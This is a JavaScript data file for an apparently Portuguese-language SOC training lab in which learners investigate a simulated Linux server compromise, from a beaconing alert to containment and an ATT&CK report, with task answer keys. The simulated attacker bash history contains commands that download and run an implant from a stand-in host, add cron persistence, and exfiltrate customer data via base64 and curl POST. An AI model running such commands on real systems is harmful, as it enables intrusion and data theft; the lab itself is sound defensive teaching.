/* Cyber Visual — data/labs/proj-soc.js
   Projeto final da formação Analista de SOC: um incidente do alerta ao relatório, num único servidor Linux.
   Junta logs de autenticação (password spraying), histórico do invasor, captura de tráfego com beacon de C2
   em TLS e exfiltração em HTTP (js/netcap.js), IOC por hash, linha do tempo, contenção e MITRE ATT&CK.
   Formato dos labs: ver data/labs/terminal.js. Tarefas com ans: true são perguntas respondidas com submit CV{...}.
   O arquivo de IOCs usa {{sha256:caminho}}: o terminal troca pelo hash real. */
(function () {
  const norm = s => String(s || '').normalize('NFD').replace(/[̀-ͯ]/g, '').toLowerCase().replace(/^cv\{|\}$/g, '').trim().replace(/[\s_]+/g, '-');
  const H = {
    app: ['10.20.10.15', '02:16:3e:a0:10:15', 'srv-app.aurora-tech.com'],
    gw: ['10.20.10.1', '02:16:3e:a0:10:01', 'gw.aurora-tech.com'],
    dns: ['10.20.0.53', '02:16:3e:a0:10:01', 'dns.aurora-tech.com', 63],
    c2: ['198.51.100.66', '02:16:3e:a0:10:01', 'cdn-update.example.net', 49]
  };
  /* beacon: a cada 60 segundos, uma conexão TLS 1.3 curta com o mesmo servidor (SNI cdn-update.example.net) */
  const P = [
    { t: 0, s: 'app:41022', d: 'dns:53', dns: { id: 0x3c11, q: 'cdn-update.example.net' } },
    { t: 0.001932, s: 'dns:53', d: 'app:41022', dns: { id: 0x3c11, q: 'cdn-update.example.net', a: ['198.51.100.66'], ttl: 60 } }
  ];
  [0, 1, 2, 3, 4].forEach(k => {
    const b = 0.004 + k * 60, A = 'app:' + (43910 + k * 2), Z = 'c2:443', j = [0.0011, 0.0013, 0.0009, 0.0012, 0.0010][k];
    P.push(
      { t: b, s: A, d: Z, f: 'S' },
      { t: b + 0.121 + j, s: Z, d: A, f: 'SA' },
      { t: b + 0.1213 + j, s: A, d: Z, f: 'A' },
      { t: b + 0.1219 + j, s: A, d: Z, f: 'PA', tls: [{ ch: 'cdn-update.example.net' }] },
      { t: b + 0.2441 + j, s: Z, d: A, f: 'PA', tls: [{ sh: 13 }, { ccs: 1 }, { app: 1176 }] },
      { t: b + 0.2447 + j, s: A, d: Z, f: 'PA', tls: [{ ccs: 1 }, { app: 53 }, { app: 214 }] },
      { t: b + 0.3672 + j, s: Z, d: A, f: 'PA', tls: [{ app: 96 }] },
      { t: b + 0.3681 + j, s: A, d: Z, f: 'FA' },
      { t: b + 0.4895 + j, s: Z, d: A, f: 'FA' },
      { t: b + 0.4899 + j, s: A, d: Z, f: 'A' }
    );
  });
  /* exfiltração: o arquivo compactado, convertido em Base64, enviado num POST em HTTP comum */
  let seed = 7, body = '';
  const B = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
  body = 'H4sIAAAAAAAAA+';
  while (body.length < 1092) { seed = (seed * 1103515245 + 12345) % 2147483648; body += B[(seed >>> 16) % 64]; }
  const E = 'app:49318', W = 'c2:80', e0 = 187.512;
  P.push(
    { t: e0, s: E, d: W, f: 'S' },
    { t: e0 + 0.1204, s: W, d: E, f: 'SA' },
    { t: e0 + 0.1207, s: E, d: W, f: 'A' },
    { t: e0 + 0.1213, s: E, d: W, f: 'PA', x: `POST /up HTTP/1.1\r\nHost: cdn-update.example.net\r\nUser-Agent: curl/8.5.0\r\nAccept: */*\r\nContent-Type: text/plain\r\nContent-Length: ${body.length}\r\n\r\n${body}` },
    { t: e0 + 0.2419, s: W, d: E, f: 'A' },
    { t: e0 + 0.2433, s: W, d: E, f: 'PA', x: 'HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: text/plain\r\nContent-Length: 2\r\n\r\nok' },
    { t: e0 + 0.2436, s: E, d: W, f: 'FA' },
    { t: e0 + 0.3640, s: W, d: E, f: 'FA' },
    { t: e0 + 0.3643, s: E, d: W, f: 'A' }
  );
  P.sort((a, b) => a.t - b.t);
  const IMPL = 'ELF\nGo build ID: "q8Zr2mXbN4vT7cWk1sLd/3fJ9pHy"\nsliver\nmtls\nhttps://cdn-update.example.net/\n/tmp/.cache/updater\n';
  window.LABS = window.LABS || [];
  window.LABS.push({
    id: 'proj-soc', mod: 'proj', n: 2, ic: 'alert',
    title: 'Projeto final: incidente no srv-app',
    lede: 'Às 3h12 o SIEM da Aurora Tech disparou um alerta de beaconing vindo do srv-app. Conduza o incidente do começo ao fim: confirme o alerta, descubra como o invasor entrou, prove o comando e controle e a exfiltração na captura de tráfego, identifique o malware pelo hash, monte a linha do tempo, contenha e feche o relatório com o MITRE ATT&CK.',
    min: 40, lvl: 'Intermediário',
    cmds: ['cat', 'grep', "awk '{print $9}'", 'sort | uniq -c', 'sudo cat', 'tshark -r', '-Y', '-T fields -e', 'sha256sum', 'ps aux', 'sudo ufw', 'sudo kill -9', 'sudo usermod -L', 'sudo crontab -r -u', 'submit'],
    cfg: {
      user: 'ana', host: 'srv-app', sudo: true,
      users: {
        ana: { uid: 1000, groups: ['ana', 'adm', 'sudo'], home: '/home/ana' },
        'svc-backup': { uid: 1005, groups: ['svc-backup'], home: '/home/svc-backup' },
        /* as contas atacadas existem no servidor; se não existissem, o sshd registraria "Failed password for invalid user ..." */
        maria: { uid: 1001, groups: ['maria'], home: '/home/maria' },
        joao: { uid: 1002, groups: ['joao'], home: '/home/joao' },
        deploy: { uid: 1003, groups: ['deploy'], home: '/home/deploy' },
        bruno: { uid: 1004, groups: ['bruno', 'sudo'], home: '/home/bruno' },
        'www-data': { uid: 33, groups: ['www-data'], home: '/var/www' }
      },
      dirs: { '/home/ana/incidente': { owner: 'ana' }, '/home/ana/intel': { owner: 'ana' }, '/tmp/.cache': { owner: 'svc-backup', mode: '755', mt: 'Dec  3 02:49' }, '/srv/dados/clientes': { owner: 'www-data', mode: '750' } },
      files: {
        '/home/ana/incidente/alerta.txt': `
ALERTA DO SIEM, severidade ALTA
Regra:        Beaconing para destino raro (conexões em intervalo regular)
Host:         srv-app (10.20.10.15), servidor da aplicação de pedidos
Destino:      198.51.100.66, porta 443
Disparo:      03/12/2026 03:12:00
Detalhe:      conexões TLS curtas, do mesmo tamanho, sempre ao mesmo destino.
              A regra só dispara depois de 20 conexões regulares seguidas.
              Nenhum outro servidor da empresa fala com esse IP.

Captura do sensor de rede do srv-app, das 03:12 às 03:16: ~/incidente/srv-app.pcap
`,
        '/var/log/auth.log': { owner: 'syslog', group: 'adm', mode: '640', c: `
Dec  3 01:10:02 srv-app CRON[1980]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)
Dec  3 02:41:07 srv-app sshd[2201]: Failed password for maria from 203.0.113.45 port 50112 ssh2
Dec  3 02:41:19 srv-app sshd[2203]: Failed password for joao from 203.0.113.45 port 50140 ssh2
Dec  3 02:41:31 srv-app sshd[2205]: Failed password for deploy from 203.0.113.45 port 50166 ssh2
Dec  3 02:41:44 srv-app sshd[2207]: Failed password for ana from 203.0.113.45 port 50191 ssh2
Dec  3 02:41:56 srv-app sshd[2209]: Failed password for bruno from 203.0.113.45 port 50218 ssh2
Dec  3 02:42:08 srv-app sshd[2211]: Failed password for svc-backup from 203.0.113.45 port 50240 ssh2
Dec  3 02:46:10 srv-app sshd[2290]: Failed password for maria from 203.0.113.45 port 50388 ssh2
Dec  3 02:46:22 srv-app sshd[2292]: Failed password for joao from 203.0.113.45 port 50394 ssh2
Dec  3 02:46:34 srv-app sshd[2294]: Failed password for deploy from 203.0.113.45 port 50399 ssh2
Dec  3 02:46:47 srv-app sshd[2296]: Failed password for ana from 203.0.113.45 port 50403 ssh2
Dec  3 02:46:59 srv-app sshd[2298]: Failed password for bruno from 203.0.113.45 port 50408 ssh2
Dec  3 02:47:13 srv-app sshd[2300]: Accepted password for svc-backup from 203.0.113.45 port 50412 ssh2
Dec  3 02:47:13 srv-app sshd[2300]: pam_unix(sshd:session): session opened for user svc-backup(uid=1005) by (uid=0)
Dec  3 03:16:20 srv-app sshd[2300]: pam_unix(sshd:session): session closed for user svc-backup
Dec  3 08:02:11 srv-app sshd[3502]: Accepted publickey for ana from 10.20.0.15 port 51544 ssh2: ED25519 SHA256:Qm4tV9yR1cX7bN2kL5pW8sE3hJ6aZ0uF4gD9iK2oM7A
` },
        '/home/svc-backup/.bash_history': { owner: 'svc-backup', mode: '600', mt: 'Dec  3 03:16', c: `
id
uname -a
mkdir -p /tmp/.cache
cd /tmp/.cache
curl -fsSL http://cdn-update.example.net/u -o updater
chmod +x updater
nohup ./updater >/dev/null 2>&1 &
(crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/.cache/updater") | crontab -
tar czf /tmp/.cache/d.tgz /srv/dados/clientes
base64 -w0 /tmp/.cache/d.tgz | curl -s -X POST --data-binary @- http://cdn-update.example.net/up
rm -f /tmp/.cache/d.tgz
exit
` },
        '/tmp/.cache/updater': { owner: 'svc-backup', mode: '755', size: 14092288, mt: 'Dec  3 02:49', c: IMPL },
        '/srv/dados/clientes/clientes.csv': { owner: 'www-data', mode: '640', size: 5242880, c: 'id;nome;cpf;email\n' },
        '/home/ana/intel/iocs.txt': { mt: 'Dec  2 18:00', c: `
# Indicadores de comprometimento (IOCs) do boletim de inteligência desta semana
# formato: hash SHA-256  família
6b3d0f1e9a2c7b5d8e4f1a0c3b6d9e2f5a8c1b4d7e0f3a6c9b2d5e8f1a4c7b0d  Emotet (carregador)
{{sha256:/tmp/.cache/updater}}  Sliver (implante de comando e controle)
c1f4a7d0b3e6c9f2a5d8b1e4c7f0a3d6b9e2c5f8a1d4b7e0c3f6a9d2b5e8c1f4  Mimikatz (roubo de credenciais)
# domínios
cdn-update.example.net  infraestrutura de C2 do Sliver
` },
        '/home/ana/incidente/relatorio-rascunho.txt': `
RELATÓRIO DO INCIDENTE IR-2026-118, srv-app (rascunho)

Linha do tempo (horário de Brasília, 03/12/2026)
02:41 a 02:46  tentativas de senha em várias contas, vindas de 203.0.113.45
02:47          login aceito da conta svc-backup, com senha, do mesmo IP
02:49          implante baixado para /tmp/.cache/updater e executado
02:49          tarefa no cron para rodar o implante a cada 5 minutos
02:49          o implante começa a contatar o C2 a cada 60 segundos
03:12          o SIEM dispara o alerta de beaconing
03:15          dados de /srv/dados/clientes enviados por HTTP ao C2
03:16          fim da sessão SSH da svc-backup

Mapeamento no MITRE ATT&CK (tática: técnica)
Acesso a credenciais: T1110.003  Força bruta: password spraying
Acesso inicial:  T1078      Contas válidas (a senha descoberta da svc-backup)
Execução:        T1059.004  Interpretador de comandos: Unix shell
Persistência:    T????????  Tarefa agendada: cron
Coleta:          T1560.001  Arquivar dados coletados: por utilitário (tar)
Comando e controle: T1105  Transferência de ferramentas (download do implante)
                 T1071.001  Protocolo de aplicação: protocolos web
Exfiltração:     T1048.003  Exfiltração por protocolo sem criptografia, fora do canal de C2

Referência rápida de técnicas do ATT&CK
T1053.003  Scheduled Task/Job: Cron
T1053.005  Scheduled Task/Job: Scheduled Task (Windows)
T1543.002  Create or Modify System Process: Systemd Service
T1098.004  Account Manipulation: SSH Authorized Keys
`
      },
      crontabs: { 'svc-backup': '*/5 * * * * /tmp/.cache/updater\n' },
      ufw: { on: true, rules: [{ act: 'ALLOW', from: '10.20.0.0/16', to: '22/tcp' }, { act: 'ALLOW', from: 'Anywhere', to: '22/tcp' }, { act: 'ALLOW', from: 'Anywhere', to: '443/tcp' }] },
      procs: [
        { pid: 1, user: 'root', cmd: '/sbin/init', start: '01:05' },
        { pid: 712, user: 'root', cmd: 'sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups', start: '01:05' },
        { pid: 840, user: 'www-data', cmd: 'node /srv/app/server.js', start: '01:06', cpu: 1.2, mem: 3.1 },
        { pid: 3141, user: 'svc-backup', cmd: '/tmp/.cache/updater', start: '02:49', cpu: 0.3, mem: 0.9, time: '0:04' },
        { pid: 3502, user: 'ana', cmd: 'sshd: ana@pts/0', start: '08:02' },
        { pid: 3510, user: 'ana', cmd: '-bash', tty: 'pts/0', start: '08:02', stat: 'Ss' }
      ],
      socks: [
        { p: 'tcp', st: 'LISTEN', l: '0.0.0.0:22', pid: 712 },
        { p: 'tcp', st: 'LISTEN', l: '0.0.0.0:443', pid: 840 },
        { p: 'tcp', st: 'ESTAB', l: '10.20.10.15:22', r: '10.20.0.15:51544', pid: 3502 },
        { p: 'tcp', st: 'ESTAB', l: '10.20.10.15:44006', r: '198.51.100.66:443', pid: 3141 }
      ],
      caps: {
        '/home/ana/incidente/srv-app.pcap': { t0: 1796278320, seed: 'srvapp-c2', h: H, p: P }
      }
    },
    tasks: [
      { t: 'O alerta', sol: 'cat ~/incidente/alerta.txt',
        d: 'Todo atendimento no SOC começa pelo alerta: o que a regra viu, em qual host e desde quando. Leia: <code>cat ~/incidente/alerta.txt</code>. <b>Beaconing</b> é quando um programa “liga para casa” em intervalos regulares, o comportamento típico de um implante esperando ordens do servidor de <b>comando e controle</b> (C2). Antes de concluir qualquer coisa, a tarefa é confirmar: é um verdadeiro positivo?',
        hint: 'cat ~/incidente/alerta.txt',
        ok: c => c.ok && /^(cat|less)\b.*alerta\.txt$/.test(c.line) },
      { t: 'As tentativas de senha', sol: "grep 'Failed password' /var/log/auth.log | awk '{print $9}' | sort | uniq -c",
        d: 'Como alguém chegou a rodar algo no srv-app? Comece pelo log de autenticação do SSH. Conte as falhas de senha por conta, juntando quatro comandos com o pipe (<code>|</code>), que passa a saída de um para a entrada do próximo: <code>grep \'Failed password\' /var/log/auth.log | awk \'{print $9}\' | sort | uniq -c</code>. O <code>awk</code> pega a 9ª palavra de cada linha (o nome da conta), o <code>sort</code> ordena e o <code>uniq -c</code> conta as repetidas.',
        hint: "grep 'Failed password' /var/log/auth.log | awk '{print $9}' | sort | uniq -c",
        ok: c => c.ok && /Failed/.test(c.line) && /uniq -c/.test(c.line) && /\bmaria\b/.test(c.out) && /svc-backup/.test(c.out) },
      { t: 'O login que entrou', sol: 'grep Accepted /var/log/auth.log',
        d: 'Agora o que deu certo: <code>grep Accepted /var/log/auth.log</code>. Uma conta de serviço, que deveria ser usada só por um processo de backup, entrou por senha a partir de um IP de fora da empresa, minutos depois das falhas.',
        hint: 'grep Accepted /var/log/auth.log',
        ok: c => c.ok && /Accepted/.test(c.line) && /auth\.log/.test(c.line) && /svc-backup/.test(c.out) },
      { t: 'Que técnica é essa?', sol: 'submit CV{password-spraying}', flag: true, ans: true,
        d: 'O mesmo IP tentou <b>muitas contas</b>, só <b>duas vezes cada</b>, com alguns minutos entre as rodadas. Na <b>força bruta</b> clássica, o atacante tenta muitas senhas numa conta só. Quando tenta poucas senhas comuns em muitas contas, para não disparar o bloqueio por tentativas erradas, a técnica tem outro nome. Qual? Responda <code>submit CV{nome-da-tecnica}</code>, com hífen no lugar do espaço.',
        hint: 'Em inglês, “borrifar” senhas pelas contas.',
        ok: c => /^(password-)?spraying$/.test(norm(c.flag)) || norm(c.flag) === 'pulverizacao-de-senhas' },
      { t: 'O que o invasor fez', sol: 'sudo cat /home/svc-backup/.bash_history',
        d: 'O bash guarda os comandos de cada conta em <code>~/.bash_history</code>. O da svc-backup só o dono lê, então use o sudo: <code>sudo cat /home/svc-backup/.bash_history</code>. Leia com calma, linha por linha: um download para uma pasta oculta em <code>/tmp</code>, um programa posto para rodar em segundo plano, uma linha nova no <b>cron</b>, um <code>tar</code> de uma pasta de dados e um <code>curl</code> que manda algo para fora.',
        hint: 'sudo cat /home/svc-backup/.bash_history',
        ok: c => c.ok && /^sudo (cat|less|tail|head)\b.*\/home\/svc-backup\/\.bash_history$/.test(c.line) },
      { t: 'O beacon na captura', sol: "tshark -r ~/incidente/srv-app.pcap -Y 'tls.handshake.type == 1' -T fields -e frame.time_relative -e ip.dst -e tls.handshake.extensions_server_name",
        d: 'Hora de confirmar pela rede. Cada beacon começa com um <b>Client Hello</b> do TLS (tipo 1 do handshake), que leva às claras o nome do servidor (o SNI). Mostre só esses pacotes, com o tempo desde o início da captura, o IP de destino e o nome: <code>tshark -r ~/incidente/srv-app.pcap -Y \'tls.handshake.type == 1\' -T fields -e frame.time_relative -e ip.dst -e tls.handshake.extensions_server_name</code>. O <code>-Y</code> é o filtro de exibição, e o <code>-T fields -e</code> escolhe as colunas.',
        hint: "tshark -r ~/incidente/srv-app.pcap -Y 'tls.handshake.type == 1' -T fields -e frame.time_relative -e ip.dst -e tls.handshake.extensions_server_name",
        ok: c => c.ok && /^tshark\b/.test(c.line) && /srv-app\.pcap/.test(c.line) && /cdn-update\.example\.net/.test(c.out) && (c.out.match(/198\.51\.100\.66/g) || []).length >= 5 && !/POST/.test(c.out) },
      { t: 'O intervalo do beacon', sol: 'submit CV{60}', flag: true, ans: true,
        d: 'Olhe a primeira coluna. De quantos em quantos segundos o srv-app abre uma conexão com o C2? Responda <code>submit CV{segundos}</code>. Pessoas não navegam com essa regularidade de relógio. Implantes mais caprichados somam uma variação aleatória (o <b>jitter</b>) para disfarçar, mas a média continua aparecendo quando se olha por tempo suficiente.',
        hint: 'Subtraia o tempo de uma linha do tempo da linha seguinte.',
        ok: c => norm(c.flag) === '60' },
      { t: 'O envio dos dados', sol: "tshark -r ~/incidente/srv-app.pcap -Y http.request -T fields -e ip.dst -e http.request.method -e http.host -e http.request.uri -e http.content_type",
        d: 'O beacon vai cifrado, mas o histórico mostrou um <code>curl</code> para o mesmo domínio por <b>HTTP</b>, sem criptografia. Procure os pedidos HTTP: <code>tshark -r ~/incidente/srv-app.pcap -Y http.request -T fields -e ip.dst -e http.request.method -e http.host -e http.request.uri -e http.content_type</code>. Se quiser ver o pedido inteiro, troque <code>-T fields ...</code> por <code>-V</code>: o corpo é um texto longo em Base64, o arquivo compactado convertido em letras.',
        hint: "tshark -r ~/incidente/srv-app.pcap -Y http.request -T fields -e ip.dst -e http.request.method -e http.host -e http.request.uri -e http.content_type",
        ok: c => c.ok && /^tshark\b/.test(c.line) && /srv-app\.pcap/.test(c.line) && /POST/.test(c.out) && /\/up\b/.test(c.out) },
      { t: 'O que saiu da empresa', sol: 'submit CV{/srv/dados/clientes}', flag: true, ans: true,
        d: 'Junte as duas fontes: a captura prova que o POST saiu às 03:15 para o C2, e o histórico mostra o que foi compactado no <code>d.tgz</code> logo antes. Qual pasta foi enviada? Responda com o caminho completo: <code>submit CV{/caminho}</code>. É essa resposta que define o impacto: dados de clientes são dados pessoais, e a <b>LGPD</b> pode exigir comunicar a ANPD e os titulares.',
        hint: 'É o último argumento do comando tar.',
        ok: c => /^\/?srv\/dados\/clientes\/?$/.test(norm(c.flag)) || norm(c.flag) === 'clientes' },
      { t: 'Identificar o malware pelo hash', sol: 'grep b3739866367f ~/intel/iocs.txt',
        d: 'Calcule a impressão digital do arquivo que o invasor deixou rodando: <code>sha256sum /tmp/.cache/updater</code>. Depois procure esse hash na lista de IOCs do time de inteligência: <code>grep COLE-AQUI ~/intel/iocs.txt</code>, colando o hash inteiro ou só os primeiros 12 caracteres. Comparar o hash identifica a família sem precisar executar o arquivo.',
        hint: 'sha256sum /tmp/.cache/updater e depois grep com o começo do hash em ~/intel/iocs.txt',
        ok: c => { const n = c.sh.node('/tmp/.cache/updater'), h = n ? c.sh.constructor.sha256(n.c) : ''; const m = c.line.match(/[0-9a-f]{8,}/g) || []; return /iocs\.txt/.test(c.line) && /Sliver/.test(c.out) && m.some(x => h.includes(x)); } },
      { t: 'A família do malware', sol: 'submit CV{sliver}', flag: true, ans: true,
        d: 'Qual é a família do implante, segundo o boletim? Responda em minúsculas: <code>submit CV{familia}</code>. O <b>Sliver</b> é uma ferramenta de C2 de código aberto feita para times de red team; criminosos também a usam. Com a família identificada, os IOCs do caso ficam completos: o hash, o caminho <code>/tmp/.cache/updater</code>, o domínio, o IP do C2 e o IP de origem do login.',
        hint: 'É a palavra que aparece depois do hash na linha encontrada.',
        ok: c => norm(c.flag) === 'sliver' },
      { t: 'Cortar o canal de C2', sol: 'sudo ufw insert 1 deny out to 198.51.100.66',
        d: 'Com o verdadeiro positivo confirmado, começa a <b>contenção</b>. Primeiro, corte a conversa com o C2 bloqueando a <b>saída</b> para o IP: <code>sudo ufw insert 1 deny out to 198.51.100.66</code>. O <code>insert 1</code> põe a regra no topo, porque o firewall para na primeira regra que casa. A regra barra as conexões novas, como cada beacon; uma conexão que já estava aberta só cai quando o processo for encerrado, que é o próximo passo. Antes de apagar ou desligar qualquer coisa, o ideal é preservar evidências: a memória do processo, uma cópia do binário e os logs.',
        hint: 'sudo ufw insert 1 deny out to 198.51.100.66',
        ok: c => (c.sh.cfg.ufw.rules || []).some(r => r.act === 'DENY' && r.dir === 'out' && r.to === '198.51.100.66') },
      { t: 'Encerrar o implante', sol: 'sudo kill -9 3141',
        d: 'Ache o processo do implante: <code>ps aux | grep updater</code>. Anote o PID e encerre com <code>sudo kill -9</code> seguido do número. Se quiser, confirme com <code>sudo ss -tnp</code> que a conexão com 198.51.100.66 sumiu junto com o processo.',
        hint: 'ps aux | grep updater e depois sudo kill -9 3141',
        ok: c => !c.sh.procs.some(p => p.pid === 3141) },
      { t: 'Travar a conta e tirar a persistência', sol: ['sudo usermod -L svc-backup', 'sudo crontab -r -u svc-backup'],
        d: 'Duas coisas trariam o invasor de volta. A senha da conta continua valendo, então trave a conta: <code>sudo usermod -L svc-backup</code>. O <code>-L</code> trava o login por senha, que foi o caminho do invasor; se ele tivesse deixado uma chave em <code>~/.ssh/authorized_keys</code>, ela também teria de sair. E o cron rodaria o implante de novo em 5 minutos; veja com <code>sudo crontab -l -u svc-backup</code> e apague com <code>sudo crontab -r -u svc-backup</code>. A missão termina quando as duas coisas estiverem feitas, em qualquer ordem.',
        hint: 'sudo usermod -L svc-backup e depois sudo crontab -r -u svc-backup',
        ok: c => !!c.sh.users['svc-backup'] && !!c.sh.users['svc-backup'].locked && !(c.sh.cfg.crontabs || {})['svc-backup'] },
      { t: 'O rascunho do relatório', sol: 'cat ~/incidente/relatorio-rascunho.txt',
        d: 'O relatório conta a história em ordem e traduz cada passo do invasor para o <b>MITRE ATT&CK</b>, a base pública de táticas (o objetivo, como persistência) e técnicas (o jeito, como o cron), cada uma com um código. Leia o rascunho: <code>cat ~/incidente/relatorio-rascunho.txt</code>. Confira a linha do tempo com o que você viu nos logs, no histórico e na captura. Uma linha da tabela ainda está sem código.',
        hint: 'cat ~/incidente/relatorio-rascunho.txt',
        ok: c => c.ok && /^(cat|less)\b.*relatorio-rascunho\.txt$/.test(c.line) },
      { t: 'Enviar a flag', sol: 'submit CV{T1053.003}', flag: true,
        d: 'Complete a tabela: qual é o código da técnica de persistência que o invasor usou, a tarefa agendada no cron? Procure na referência rápida, no fim do rascunho, e envie: <code>submit CV{código}</code>.',
        hint: 'Na referência rápida, procure a linha que termina em Cron.',
        ok: c => /^CV\{t1053\.003\}$/i.test(c.flag) }
    ],
    end: 'Você conduziu um incidente inteiro, do alerta ao relatório. Competências demonstradas:' +
      '<br>• <b>Triagem de alertas:</b> leu um alerta de beaconing e o confirmou como verdadeiro positivo com evidências de três fontes.' +
      '<br>• <b>Análise de logs no Linux:</b> encadeou <code>grep</code>, <code>awk</code>, <code>sort</code> e <code>uniq -c</code> para reconhecer um password spraying e o login aceito.' +
      '<br>• <b>Análise de tráfego:</b> usou filtros e campos do <code>tshark</code> para provar o beacon de C2 a cada 60 segundos (pelo SNI) e a exfiltração em HTTP.' +
      '<br>• <b>Inteligência de ameaças:</b> identificou o implante Sliver pelo hash SHA-256 e reuniu os IOCs do caso.' +
      '<br>• <b>Linha do tempo:</b> correlacionou log, histórico de comandos e captura num relato em ordem, de 02:41 a 03:15.' +
      '<br>• <b>Contenção:</b> bloqueou a saída para o C2, encerrou o implante, travou a conta e removeu a persistência no cron.' +
      '<br>• <b>Relatório:</b> mapeou o ataque no MITRE ATT&CK e apontou o impacto em dados pessoais (LGPD).' +
      '<br><br>A mesma investigação também poderia ser feita no SIEM, com KQL (trilha SIEM e KQL), ou num servidor Windows, com PowerShell (trilha Windows e PowerShell). Para fechar o caso de verdade ainda faltariam: trocar as senhas das contas atacadas, permitir SSH só com chave e só da rede interna, apagar o implante guardando cópia como evidência, procurar o hash e o domínio nos outros servidores e fazer a reunião de lições aprendidas.'
  });
})();
